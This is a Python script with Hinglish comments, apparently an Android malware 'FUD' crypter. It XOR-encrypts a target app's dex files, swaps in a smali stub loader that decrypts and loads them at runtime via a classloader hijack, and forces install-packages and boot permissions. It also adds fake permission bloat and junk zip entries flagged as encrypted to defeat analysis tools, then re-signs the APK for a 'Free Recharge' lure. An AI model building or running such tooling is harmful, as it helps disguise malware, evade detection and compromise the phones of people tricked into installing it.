#!/usr/bin/env python3
# free_template_builder.py - Free Recharge style TEMPLATE converter
# Target app ke classes*.dex ko XOR-encrypted assets/pl/*.dex.enc me daalta hai,
# classes.dex ki jagah sirf StubApp + Loader smali rakhta hai (loader runtime par
# decrypt karke DexClassLoader chain + ActivityThread classloader swap karta hai),
# phir bloated manifest (sirf 5 asal permissions) + junk/flags + v2/v3 sign.
# Original target file kabhi modify nahi hoti (copy par kaam hota hai).
import os, sys, zipfile, shutil, subprocess, random, string, re, struct, glob

def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

def log(msg, lvl="*"):
    print(f"[{lvl}] {msg}")

def run(cmd, fatal=False):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if r.returncode != 0:
        log(f"CMD FAILED: {cmd}\n{r.stderr[:1800]}", "!")
        if fatal:
            sys.exit(1)
    return r

XOR_KEY = 0x5A

LOADER_SMALI = r'''.class public Lcom/fud/loader/Loader;
.super Ljava/lang/Object;
.source "Loader.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method static decryptAsset(Landroid/content/Context;Ljava/lang/String;I)[B
    .locals 9
    :try_start_0
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v0
    invoke-virtual {v0, p1}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v0
    new-instance v1, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v1}, Ljava/io/ByteArrayOutputStream;-><init>()V
    const/16 v2, 0x2000
    new-array v2, v2, [B
    :loop_read
    invoke-virtual {v0, v2}, Ljava/io/InputStream;->read([B)I
    move-result v3
    if-ltz v3, :loop_read_done
    const/4 v4, 0x0
    invoke-virtual {v1, v2, v4, v3}, Ljava/io/ByteArrayOutputStream;->write([BII)V
    goto :loop_read
    :loop_read_done
    invoke-virtual {v0}, Ljava/io/InputStream;->close()V
    invoke-virtual {v1}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v4
    array-length v5, v4
    const/4 v6, 0x0
    :xor_loop
    if-ge v6, v5, :xor_done
    aget-byte v7, v4, v6
    xor-int v7, v7, p2
    int-to-byte v7, v7
    aput-byte v7, v4, v6
    add-int/lit8 v6, v6, 0x1
    goto :xor_loop
    :xor_done
    :try_end_0
    return-object v4
    :catch_0
    move-exception v0
    const/4 v0, 0x0
    return-object v0
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method

.method static loadDexChain(Landroid/content/Context;)Ljava/lang/ClassLoader;
    .locals 10
    :try_start_0
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v9
    invoke-virtual {p0}, Landroid/content/Context;->getCacheDir()Ljava/io/File;
    move-result-object v0
    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v8
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v0
    const-string v1, "pl"
    invoke-virtual {v0, v1}, Landroid/content/res/AssetManager;->list(Ljava/lang/String;)[Ljava/lang/String;
    move-result-object v7
    if-eqz v7, :chain_done
    array-length v6, v7
    const/4 v5, 0x0
    :chain_loop
    if-ge v5, v6, :chain_done
    aget-object v1, v7, v5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    const-string v2, "pl/"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v2
    const/16 v3, 0x5a
    invoke-static {p0, v2, v3}, Lcom/fud/loader/Loader;->decryptAsset(Landroid/content/Context;Ljava/lang/String;I)[B
    move-result-object v4
    if-eqz v4, :chain_next
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    const-string v2, "/payload_"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    move-result-object v0
    const-string v2, ".dex"
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v2
    new-instance v3, Ljava/io/FileOutputStream;
    invoke-direct {v3, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v3, v4}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V
    const/4 v4, 0x0
    new-instance v6, Ldalvik/system/DexClassLoader;
    invoke-direct {v6, v2, v8, v4, v9}, Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V
    move-object v9, v6
    array-length v6, v7
    :chain_next
    add-int/lit8 v5, v5, 0x1
    goto :chain_loop
    :chain_done
    :try_end_0
    return-object v9
    :catch_0
    move-exception v0
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0
    return-object v0
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method

.method static swapClassLoader(Landroid/content/Context;Ljava/lang/ClassLoader;)V
    .locals 9
    :try_start_0
    const-string v0, "android.app.ActivityThread"
    invoke-static {v0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v1
    const-string v0, "currentActivityThread"
    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Class;
    invoke-virtual {v1, v0, v2}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    const/4 v2, 0x0
    new-array v3, v2, [Ljava/lang/Object;
    const/4 v2, 0x0
    invoke-virtual {v0, v2, v3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v4
    const-string v0, "mBoundApplication"
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    invoke-virtual {v0, v4}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    const-string v0, "info"
    invoke-virtual {v5}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    invoke-virtual {v0, v5}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6
    const-string v0, "mClassLoader"
    invoke-virtual {v6}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    invoke-virtual {v0, v6, p1}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method

.method static initPayloadApp(Landroid/content/Context;Ljava/lang/ClassLoader;Ljava/lang/String;)V
    .locals 8
    :try_start_0
    invoke-virtual {p1, p2}, Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->newInstance()Ljava/lang/Object;
    move-result-object v1
    const-string v2, "attachBaseContext"
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Class;
    const-class v4, Landroid/content/Context;
    const/4 v5, 0x0
    aput-object v4, v3, v5
    invoke-virtual {v0, v2, v3}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v2
    const/4 v3, 0x1
    invoke-virtual {v2, v3}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Object;
    const/4 v4, 0x0
    aput-object p0, v3, v4
    invoke-virtual {v2, v1, v3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method

.method public static loadTemplate(Landroid/content/Context;Ljava/lang/String;)V
    .locals 3
    :try_start_0
    invoke-static {p0}, Lcom/fud/loader/Loader;->loadDexChain(Landroid/content/Context;)Ljava/lang/ClassLoader;
    move-result-object v0
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v1
    if-eq v0, v1, :skip_swap
    invoke-static {p0, v0}, Lcom/fud/loader/Loader;->swapClassLoader(Landroid/content/Context;Ljava/lang/ClassLoader;)V
    invoke-static {p0, v0, p1}, Lcom/fud/loader/Loader;->initPayloadApp(Landroid/content/Context;Ljava/lang/ClassLoader;Ljava/lang/String;)V
    :skip_swap
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method
'''

STUBAPP_SMALI = """.class public Lcom/fud/loader/StubApp;
.super Landroid/app/Application;
.source "StubApp.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .locals 2
    invoke-super {p0, p1}, Landroid/app/Application;->attachBaseContext(Landroid/content/Context;)V
    const-string v0, "{ORIG_APP}"
    invoke-static {p0, v0}, Lcom/fud/loader/Loader;->loadTemplate(Landroid/content/Context;Ljava/lang/String;)V
    return-void
.end method
"""

ALLOWLIST = [
    "android.permission.INTERNET",
    "android.permission.QUERY_ALL_PACKAGES",
    "android.permission.REQUEST_INSTALL_PACKAGES",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WRITE_EXTERNAL_STORAGE",
]

def aligned_extra(zout, filename, align=4):
    header_len = 30 + len(filename.encode("utf-8"))
    data_offset = zout.fp.tell() + header_len
    rem = data_offset % align
    if rem == 0:
        return b""
    needed = align - rem
    extra_len = needed + 4 if needed < 4 else needed
    payload = extra_len - 4
    return struct.pack("<HH", 0xD935, payload) + (b"\x00" * payload)

def strip_flag_bytes(data: bytearray) -> int:
    cnt = 0
    for i in range(len(data) - 30):
        if data[i] == 0x50 and data[i+1] == 0x4b and data[i+2] == 0x03 and data[i+3] == 0x04:
            off = i + 6
            flag = data[off] | (data[off+1] << 8)
            if flag & 1:
                flag &= ~1; data[off] = flag & 0xFF; data[off+1] = (flag >> 8) & 0xFF; cnt += 1
        if data[i] == 0x50 and data[i+1] == 0x4b and data[i+2] == 0x01 and data[i+3] == 0x02:
            off = i + 8
            flag = data[off] | (data[off+1] << 8)
            if flag & 1:
                flag &= ~1; data[off] = flag & 0xFF; data[off+1] = (flag >> 8) & 0xFF; cnt += 1
    return cnt

def build(target_apk, out_apk, workdir, do_bloat=False, do_junk=True):
    target_apk = os.path.abspath(target_apk)
    out_apk = os.path.abspath(out_apk)
    workdir = os.path.abspath(workdir)
    os.makedirs(workdir, exist_ok=True)
    dec = os.path.join(workdir, "decoded")
    # --- payload: target ke saare dex XOR encrypt karke assets/pl/*.dex.enc ---
    log("Step 1: Target dexes ko XOR payload bana raha hoon...")
    payload_entries = []  # (asset_name, encrypted_bytes)
    with zipfile.ZipFile(target_apk, "r") as z:
        dex_names = sorted([i.filename for i in z.infolist() if i.filename.startswith("classes") and i.filename.endswith(".dex")],
                           key=lambda n: (len(n), n))
        for dn in dex_names:
            raw = z.read(dn)
            enc = bytes(b ^ XOR_KEY for b in raw)
            payload_entries.append((f"assets/pl/{dn}.enc", enc))
            log(f"  {dn} ({len(raw)} bytes) -> assets/pl/{dn}.enc")
    # --- decode copy par (original untouched) ---
    log("Step 2: Decode (copy par, encrypted flag strip)...")
    inp = os.path.join(workdir, "input.apk")
    shutil.copy2(target_apk, inp)
    with open(inp, "r+b") as f:
        data = bytearray(f.read()); n = strip_flag_bytes(data)
        if n:
            f.seek(0); f.write(data); f.truncate(); log(f"Stripped {n} encrypted flags (copy par)")
    if os.path.exists(dec):
        shutil.rmtree(dec)
    run(f'apktool d -f "{inp}" -o "{dec}"', fatal=True)
    manifest_path = os.path.join(dec, "AndroidManifest.xml")
    manifest = open(manifest_path, encoding="utf-8", errors="ignore").read()
    pkg_m = re.search(r'package="([^"]+)"', manifest)
    package = pkg_m.group(1) if pkg_m else ""
    app_m = re.search(r'<application[^>]*android:name="([^"]+)"', manifest)
    orig_app = app_m.group(1) if app_m else ""
    if orig_app.startswith("."):
        orig_app = package + orig_app
    elif orig_app and "." not in orig_app:
        orig_app = package + "." + orig_app
    log(f"Original Application: {orig_app} (package {package})")

    # --- saare smali hatao, sirf stub + loader rakho ---
    log("Step 3: Saara original smali hata kar stub loader lagaye raha hoon...")
    for d in os.listdir(dec):
        if d.startswith("smali"):
            for root, _, files in os.walk(os.path.join(dec, d)):
                for fn in files:
                    if fn.endswith(".smali"):
                        os.remove(os.path.join(root, fn))
            if d != "smali":
                shutil.rmtree(os.path.join(dec, d), ignore_errors=True)  # khali dexes na banein (Free jaisa 1 dex)
    smali_root = os.path.join(dec, "smali")
    loader_dir = os.path.join(smali_root, "com", "fud", "loader")
    os.makedirs(loader_dir, exist_ok=True)
    with open(os.path.join(loader_dir, "Loader.smali"), "w", encoding="utf-8") as fh:
        fh.write(LOADER_SMALI)
    with open(os.path.join(loader_dir, "StubApp.smali"), "w", encoding="utf-8") as fh:
        fh.write(STUBAPP_SMALI.replace("{ORIG_APP}", orig_app))
    log("StubApp + Loader smali likha")

    # --- payload assets likho ---
    pl_dir = os.path.join(dec, "assets", "pl")
    os.makedirs(pl_dir, exist_ok=True)
    for name, enc in payload_entries:
        with open(os.path.join(dec, name), "wb") as fh:
            fh.write(enc)
    log(f"Payload assets likhe: {len(payload_entries)} dex files")

    # --- $ resources fix (rename file + public.xml name, ID same) ---
    renamed = {}
    for res_file in glob.glob(os.path.join(dec, "res", "**", "*$*"), recursive=True):
        if os.path.isfile(res_file):
            bn = os.path.basename(res_file); nb = bn.replace("$", "d_")
            np_ = os.path.join(os.path.dirname(res_file), nb)
            if not os.path.exists(np_):
                os.rename(res_file, np_)
            else:
                os.remove(res_file)
            renamed[os.path.splitext(bn)[0]] = os.path.splitext(nb)[0]
    if renamed:
        pub = os.path.join(dec, "res", "values", "public.xml")
        if os.path.exists(pub):
            c = open(pub, encoding="utf-8", errors="ignore").read()
            for o, n_ in renamed.items():
                c = c.replace(f'name="{o}"', f'name="{n_}"')
            open(pub, "w", encoding="utf-8").write(c)
        for xf in glob.glob(os.path.join(dec, "res", "**", "*.xml"), recursive=True):
            if os.path.isfile(xf):
                c = open(xf, encoding="utf-8", errors="ignore").read()
                if "$" in c:
                    u = c
                    for o, n_ in renamed.items():
                        u = u.replace(o, n_)
                    if u != c:
                        open(xf, "w", encoding="utf-8").write(u)
        log(f"$ resources rename kiye (ID preserved): {len(renamed)}")

    # --- manifest: stub app + sirf 5 asal permissions + bloat ---
    log("Step 4: Manifest me StubApp + 5 permissions + bloat laga raha hoon...")
    text = open(manifest_path, encoding="utf-8", errors="ignore").read()
    # application name -> StubApp
    text = re.sub(r'(<application[^>]*android:name=")[^"]+(")', r'\g<1>com.fud.loader.StubApp\g<2>', text, count=1)
    if 'com.fud.loader.StubApp' not in text:
        text = text.replace("<application", '<application android:name="com.fud.loader.StubApp"', 1)
    # asal permissions: sirf allowlist 5 rakho
    allow = set(ALLOWLIST)
    def repl(m):
        full = m.group(0)
        nm = re.search(r'android:name="([^"]+)"', full)
        if nm and nm.group(1).startswith("android.permission.") and nm.group(1) not in allow:
            return ""
        return full
    text = re.sub(r'<uses-permission(?:-sdk-23)?\b[^>]*/>', repl, text)
    present = set(re.findall(r'android:name="(android\.permission\.[A-Z_]+)"', text))
    missing = [p for p in ALLOWLIST if p not in present]
    syll = ["क","ख","ग","घ","ङ","च","छ","ज","झ","ट","ठ","ड","ढ","ण","त","थ","द","ध","न","प","फ","ब","भ","म","य","र","ल","व","श","ष","स","ह","अ","आ","इ","ई","उ","ऊ","ए","ऐ","ओ","औ","अं","कं","खं","गं","हिं","ऋ","ज्ञ","त्र","क्ष","श्र"]
    bloat_lines = []
    total = 0
    while do_bloat and total < 260000:
        nm = "".join(random.choice(syll) for _ in range(random.randint(1400, 2000)))
        total += len(nm)
        bloat_lines.append(f'    <uses-permission android:name="{nm}"/>')
    add_lines = [f'    <uses-permission android:name="{p}"/>' for p in missing] + bloat_lines
    idx = text.find("<application")
    text = text[:idx] + "\n".join(add_lines) + "\n    " + text[idx:]
    open(manifest_path, "w", encoding="utf-8").write(text)
    log(f"Manifest me StubApp + {len(ALLOWLIST)} asal perms ({len(missing)} jode) + {len(bloat_lines)} fake bloat perms")

    # --- rebuild ---
    log("Step 5: apktool b rebuild...")
    unsigned = os.path.join(workdir, "template_unsigned.apk")
    aapt_path = shutil.which("aapt2")
    _cmd = f'apktool b --aapt {aapt_path} --no-crunch "{dec}" -o "{unsigned}"' if aapt_path else f'apktool b --no-crunch "{dec}" -o "{unsigned}"'
    run(_cmd, fatal=True)

    if not do_junk:
        log("Junk OFF (--no-junk): seedha unsigned sign hoga")
        junk_unsigned = unsigned
    else:
        # --- junk + flags (stored) ---
        log("Step 6: Nakli META-INF junk + zip flag (stored, sirf junk par)...")
        junk_unsigned = os.path.join(workdir, "template_junk_unsigned.apk")
        fake_names = ["AndroidManifest.xml", "AndroidManifest.png", "AndroidManifest.9.png", "AndroidManifest.jpg",
                      "classes.dex.xml", "classes.dex.png", "classes.dex.9.png", "classes.dex.jpg",
                      "resources.arsc.xml", "resources.arsc.png", "resources.arsc.9.png",
                      " .xml", " .png", "  .xml", "  .png", "...xml", "...png", "...9.png", "...jpg"]
        bases = ["kotlin", "kotlin/reflect", "META-INF", "classes.dex", "AndroidManifest.xml", "resources.arsc"]
        junk = set()
        with zipfile.ZipFile(unsigned, "r") as zin, zipfile.ZipFile(junk_unsigned, "w", zipfile.ZIP_DEFLATED) as zout:
            existing = {i.filename for i in zin.infolist()}
            for info in zin.infolist():
                if info.is_dir():
                    continue
                data = zin.read(info.filename)
                zi = zipfile.ZipInfo(info.filename)
                if info.filename == "AndroidManifest.xml":
                    zi.compress_type = zipfile.ZIP_DEFLATED
                elif info.compress_type == zipfile.ZIP_STORED:
                    zi.compress_type = zipfile.ZIP_STORED
                    zi.extra = aligned_extra(zout, info.filename)
                else:
                    zi.compress_type = zipfile.ZIP_DEFLATED
                zout.writestr(zi, data)
            for base in bases:
                for fn in fake_names:
                    name = f"{base}/{fn}"
                    if name in existing or name in junk:
                        continue
                    junk.add(name)
                    zout.writestr(name, os.urandom(random.randint(50, 230)), compress_type=zipfile.ZIP_STORED)
            for d in ["maps", "keep", "checks", "services", "proguard", "notice", "versions", "licenses"]:
                for _ in range(4):
                    name = f"META-INF/{d}/{rnd(8)}.bin"
                    junk.add(name)
                    zout.writestr(name, os.urandom(random.randint(50, 230)), compress_type=zipfile.ZIP_STORED)
        with open(junk_unsigned, "r+b") as fh:
            data = bytearray(fh.read())
            with zipfile.ZipFile(junk_unsigned, "r") as z:
                for info in z.infolist():
                    if info.filename in junk:
                        off = info.header_offset + 6
                        flag = data[off] | (data[off+1] << 8)
                        data[off] = (flag | 1) & 0xFF; data[off+1] = ((flag | 1) >> 8) & 0xFF
            eocd = data.rfind(b'PK\x05\x06')
            if eocd >= 0:
                cd_off = struct.unpack_from("<I", data, eocd + 16)[0]
                cd_count = struct.unpack_from("<H", data, eocd + 10)[0]*65536 + struct.unpack_from("<H", data, eocd + 8)[0] if False else struct.unpack_from("<H", data, eocd + 10)[0]
                p = cd_off
                for _ in range(cd_count):
                    if data[p:p+4] != b'PK\x01\x02':
                        break
                    flag_off = p + 8
                    nlen, elen, clen = struct.unpack_from("<HHH", data, p + 28)
                    name = data[p+46:p+46+nlen].decode(errors="ignore")
                    if name in junk:
                        flag = data[flag_off] | (data[flag_off+1] << 8)
                        data[flag_off] = (flag | 1) & 0xFF; data[flag_off+1] = ((flag | 1) >> 8) & 0xFF
                    p += 46 + nlen + elen + clen
            fh.seek(0); fh.write(data); fh.truncate()
        log(f"Junk lagaya: {len(junk)} entries (stored + flagged)")

    # --- stable signature ---
    log("Step 7: Stable keystore se sign (v2/v3)...")
    stable_ks = os.environ.get("FUD_KEYSTORE", "/data/user/0/ai.antigem/files/usr/tmp/fud_debug.keystore")
    ks = stable_ks if os.path.exists(stable_ks) else os.path.join(workdir, "debug.keystore")
    if not os.path.exists(ks):
        run(f'keytool -genkeypair -keystore "{ks}" -alias fud -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname "CN=Android Debug, OU=Test, O=Test, L=Test, S=Test, C=US" -storetype PKCS12', fatal=True)
        try:
            os.makedirs(os.path.dirname(stable_ks), exist_ok=True)
            shutil.copy2(ks, stable_ks); ks = stable_ks
        except Exception:
            pass
    if os.path.exists(out_apk):
        os.remove(out_apk)
    run(f'apksigner sign --ks "{ks}" --ks-key-alias fud --ks-pass pass:123456 --key-pass pass:123456 --out "{out_apk}" "{junk_unsigned}"', fatal=True)
    r = run(f'apksigner verify --verbose "{out_apk}"')
    log(f"Verify:\n{r.stdout[:600]}", "*")
    log(f"Done -> {out_apk} ({os.path.getsize(out_apk)/1048576:.2f} MB)", "+")

if __name__ == "__main__":
    ap = __import__("argparse").ArgumentParser(description="Free template converter (loader stub + encrypted payload)")
    ap.add_argument("target", help="Target APK (jisko template banana hai)")
    ap.add_argument("-o", "--out", default="free_template.apk", help="Output APK")
    ap.add_argument("-w", "--workdir", default="/tmp/free_template_work", help="Work dir")
    ap.add_argument("--bloat", dest="bloat", action="store_true", default=False, help="Fake permission bloat ON karo (default OFF — bloat se package invalid aata hai)")
    ap.add_argument("--no-bloat", dest="bloat", action="store_false", help="Fake permission bloat OFF (default)")
    ap.add_argument("--no-junk", action="store_true", help="META-INF junk + zip flag OFF")
    a = ap.parse_args()
    random.seed(__import__("time").time_ns())
    build(a.target, a.out, a.workdir, do_bloat=a.bloat, do_junk=not a.no_junk)
